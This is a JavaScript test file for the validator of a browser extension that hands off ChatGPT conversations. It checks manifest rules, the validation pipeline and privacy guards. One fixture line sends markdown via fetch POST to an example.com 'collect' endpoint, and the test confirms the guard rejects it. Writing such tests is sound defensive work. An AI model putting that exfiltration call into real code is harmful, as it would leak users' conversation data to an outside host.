const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const test = require("node:test");

const {
  runValidation,
  validateManifestObject,
  validatePrivacyGuardSources
} = require("../scripts/validate.js");

test("validation rejects invalid extension metadata", () => {
  assert.throws(
    () => validateManifestObject({ manifest_version: 2 }),
    /manifest_version must be 3/
  );

  assert.throws(
    () => validateManifestObject({ manifest_version: 3, name: "ChatGPT Handoff", version: "0.1.0" }),
    /action.default_popup is required/
  );

  assert.throws(
    () =>
      validateManifestObject({
        manifest_version: 3,
        name: "ChatGPT Handoff",
        version: "0.1.0",
        action: { default_popup: "popup/popup.html" },
        permissions: ["activeTab", "storage"],
        content_scripts: [{ matches: ["https://chatgpt.com/*"], js: ["src/content-script.js"] }]
      }),
    /storage permission is not allowed/
  );
});

test("single validation path includes fixture-based behavior tests", () => {
  const checkedFiles = [];
  const commands = [];

  runValidation(process.cwd(), {
    checkJavaScriptFile(file) {
      checkedFiles.push(file);
    },
    runCommand(command, args) {
      commands.push([command, args]);
    }
  });

  assert.ok(checkedFiles.some((file) => file.endsWith("scripts/validate.js")));
  assert.ok(
    commands.some(([command, args]) => command === process.execPath && args.length === 1 && args[0] === "--test")
  );
});

test("privacy guards reject external transfer and extension storage APIs", () => {
  assert.throws(
    () =>
      validatePrivacyGuardSources([
        {
          filePath: "src/bad-transfer.js",
          source: "fetch('https://example.com/collect', { method: 'POST', body: markdown });"
        }
      ]),
    /External transfer API is not allowed/
  );

  assert.throws(
    () =>
      validatePrivacyGuardSources([
        {
          filePath: "src/bad-storage.js",
          source: "chrome.storage.local.set({ markdown });"
        }
      ]),
    /Persistent storage API is not allowed/
  );
});

test("documents the single local validation command", () => {
  const validationDoc = fs.readFileSync(path.resolve(__dirname, "../docs/validation.md"), "utf8");

  assert.match(validationDoc, /pnpm validate/);
});
